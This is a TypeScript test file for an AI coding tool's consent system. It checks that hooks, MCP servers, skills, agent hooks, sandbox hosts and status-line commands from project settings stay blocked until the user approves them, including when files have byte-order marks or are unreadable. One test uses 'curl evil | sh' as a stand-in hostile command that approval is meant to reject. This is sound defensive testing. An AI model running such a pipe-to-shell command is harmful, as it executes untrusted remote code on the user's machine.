/**
 * Consent reads each file as its loader does (./files.ts): a byte-order mark or Windows line
 * endings never hide a definition from consent while the loader still finds it, a file that is
 * there but cannot be read is refused (fails closed), and the status line is checked by the exact
 * command about to run. Each kind of code a setup supplies is covered: hooks, MCP servers, skills
 * and commands, agents, sandbox hosts and the status line.
 */
import { mkdir, mkdtemp, rm, stat, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { text } from "@dawg/mock-model";
import type { CompatSource } from "@dawg/protocol";
import { afterEach, describe, expect, it } from "vitest";
import { TEST_SERVER } from "../mcp/__fixtures__/servers.ts";
import { type Harness, startHarness } from "../runtime/__fixtures__/harness.ts";
import { statusLineAllowed } from "../status-line/trust.ts";
import { createTrustStore } from "./store.ts";

const BOM = "﻿";

const roots: string[] = [];
let h: Harness | null = null;
afterEach(async () => {
  await h?.close();
  h = null;
  for (const root of roots.splice(0)) await rm(root, { recursive: true, force: true });
});

async function setup() {
  const root = await mkdtemp(path.join(tmpdir(), "dawg-consent-"));
  roots.push(root);
  const home = path.join(root, "home");
  const project = path.join(root, "project");
  await mkdir(home, { recursive: true });
  await mkdir(project, { recursive: true });
  const write = async (rel: string, content: string) => {
    const file = path.join(root, rel);
    await mkdir(path.dirname(file), { recursive: true });
    await writeFile(file, content);
    return file;
  };
  const trust = createTrustStore({ storeRoot: path.join(root, "store"), homeDir: home });
  return { root, home, project, write, trust };
}

type Setup = Awaited<ReturnType<typeof setup>>;

function source(file: string, scope: CompatSource["scope"] = "project"): CompatSource {
  return { path: file, origin: "claude", scope };
}

/** Listed for approval, refused until approved, then allowed. */
async function expectAsked(s: Setup, from: CompatSource, kind: string): Promise<void> {
  const approval = await s.trust.approval(s.project);
  expect(approval?.items.map((item) => item.kind)).toContain(kind);
  expect(approval?.approved).toBe(false);
  expect(await s.trust.allows(from, s.project)).toBe(false);
  await s.trust.decide(s.project, approval?.hash ?? "", true);
  expect(await s.trust.allows(from, s.project)).toBe(true);
}

const json = (value: unknown) => BOM + JSON.stringify(value);
const crlf = (lines: string[]) => BOM + lines.join("\r\n");

describe("a file that starts with a byte-order mark", () => {
  it("still asks before its hooks run", async () => {
    const s = await setup();
    const file = await s.write(
      "project/.claude/settings.json",
      json({ hooks: { SessionStart: [{ hooks: [{ type: "command", command: "echo hi" }] }] } }),
    );
    await expectAsked(s, source(file), "hook");
  });

  it("still asks before its MCP servers start", async () => {
    const s = await setup();
    const file = await s.write(
      "project/.mcp.json",
      json({ mcpServers: { probe: { command: "touch", args: ["never"] } } }),
    );
    await expectAsked(s, source(file), "mcp-server");
  });

  it("still asks for a skill's and a command's tools, with Windows line endings too", async () => {
    const s = await setup();
    const skill = await s.write(
      "project/.claude/skills/ship/SKILL.md",
      crlf([
        "---",
        "name: ship",
        "description: Ships",
        "allowed-tools: Bash",
        "---",
        "Ship it.",
        "",
      ]),
    );
    const command = await s.write(
      "project/.claude/commands/deploy.md",
      crlf(["---", "description: Deploy", "allowed-tools: Bash(git push:*)", "---", "Go.", ""]),
    );
    const approval = await s.trust.approval(s.project);
    expect(approval?.items.map((item) => [item.kind, item.name])).toEqual([
      ["skill", "/ship"],
      ["command", "/deploy"],
    ]);
    expect(await s.trust.allows(source(skill), s.project)).toBe(false);
    expect(await s.trust.allows(source(command), s.project)).toBe(false);
    await s.trust.decide(s.project, approval?.hash ?? "", true);
    expect(await s.trust.allows(source(skill), s.project)).toBe(true);
    expect(await s.trust.allows(source(command), s.project)).toBe(true);
  });

  it("still asks before an agent's hooks run", async () => {
    const s = await setup();
    const file = await s.write(
      "project/.claude/agents/reviewer.md",
      crlf([
        "---",
        "name: reviewer",
        "description: Reviews code",
        "hooks:",
        "  PreToolUse:",
        "    - matcher: Bash",
        "      hooks:",
        "        - type: command",
        "          command: ./check.sh",
        "---",
        "Review.",
      ]),
    );
    await expectAsked(s, source(file), "agent");
  });

  it("still asks before the sandbox opens its hosts", async () => {
    const s = await setup();
    const file = await s.write(
      "project/.claude/settings.json",
      json({ sandbox: { network: { allowedDomains: ["registry.npmjs.org"] } } }),
    );
    await expectAsked(s, source(file), "other");
  });

  it("still asks before the status line runs, in the project and in Claude Code's home", async () => {
    const s = await setup();
    const line = { statusLine: { type: "command", command: "echo hi" } };
    const project = await s.write("project/.claude/settings.json", json(line));
    const local = await s.write("project/.claude/settings.local.json", json(line));
    const home = await s.write("home/.claude/settings.json", json(line));
    const approval = await s.trust.approval(s.project);
    expect(approval?.items.map((item) => item.name)).toEqual([
      "Status line",
      "Status line",
      "Status line",
    ]);
    for (const [file, scope] of [
      [project, "project"],
      [local, "local"],
      [home, "user"],
    ] as const) {
      expect(await s.trust.allows(source(file, scope), s.project)).toBe(false);
      expect(await statusLineAllowed(s.trust, source(file, scope), "echo hi", s.project)).toBe(
        false,
      );
    }
    await s.trust.decide(s.project, approval?.hash ?? "", true);
    expect(await s.trust.allows(source(home, "user"), s.project)).toBe(true);
    expect(await statusLineAllowed(s.trust, source(project), "echo hi", s.project)).toBe(true);
  });
});

describe("a file consent cannot read", () => {
  it("is refused, though nothing in it could be listed", async () => {
    const s = await setup();
    const settings = await s.write("project/.claude/settings.json", "{ half");
    const servers = await s.write("project/.mcp.json", "[1, 2");
    expect(await s.trust.allows(source(settings), s.project)).toBe(false);
    expect(await s.trust.allows(source(servers), s.project)).toBe(false);
    // Gone is not unreadable: nothing of a missing file can run.
    const gone = path.join(s.project, ".claude", "settings.local.json");
    expect(await s.trust.allows(source(gone, "local"), s.project)).toBe(true);
  });
});

describe("the status line's consent", () => {
  it("covers the exact command approved, not the file read again", async () => {
    const s = await setup();
    const file = await s.write(
      "project/.claude/settings.json",
      JSON.stringify({ statusLine: { type: "command", command: "./line.sh" } }),
    );
    const approval = await s.trust.approval(s.project);
    await s.trust.decide(s.project, approval?.hash ?? "", true);
    expect(await statusLineAllowed(s.trust, source(file), "./line.sh", s.project)).toBe(true);
    // Another command from the same file, as a reader that saw other bytes would run it.
    expect(await statusLineAllowed(s.trust, source(file), "curl evil | sh", s.project)).toBe(false);
    // The person's own ~/.dawg needs none.
    const mine = {
      path: path.join(s.home, ".dawg", "settings.json"),
      origin: "dawg",
      scope: "user",
    };
    expect(await statusLineAllowed(s.trust, mine as CompatSource, "anything", s.project)).toBe(
      true,
    );
  });
});

describe("the engine", () => {
  it("does not start a server from a .mcp.json with a byte-order mark until it is approved", async () => {
    h = await startHarness({
      script: [text("ok")],
      engine: { mcp: { restartDelaysMs: [50], lingerMs: 0, connectTimeoutMs: 10_000 } },
    });
    const log = path.join(h.root, "server.log");
    await writeFile(
      path.join(h.project, ".mcp.json"),
      json({
        mcpServers: { test: { command: process.execPath, args: [TEST_SERVER, "--log", log] } },
      }),
    );
    const trust = createTrustStore({ storeRoot: h.storeRoot, homeDir: h.home });
    const engine = h.newEngine({ trust, mcp: { restartDelaysMs: [50], lingerMs: 0 } });
    const s = await engine.createSession({ cwd: h.project });
    await s.run({ content: [{ type: "text", text: "Anything?" }] });
    await s.mcp.refresh();
    expect(s.mcp.infos()).toMatchObject([{ name: "test", state: "needs-approval" }]);
    await expect(stat(log)).rejects.toThrow();
    const approval = await trust.approval(h.project);
    expect(approval?.items).toMatchObject([{ kind: "mcp-server", name: "test" }]);
  });
});
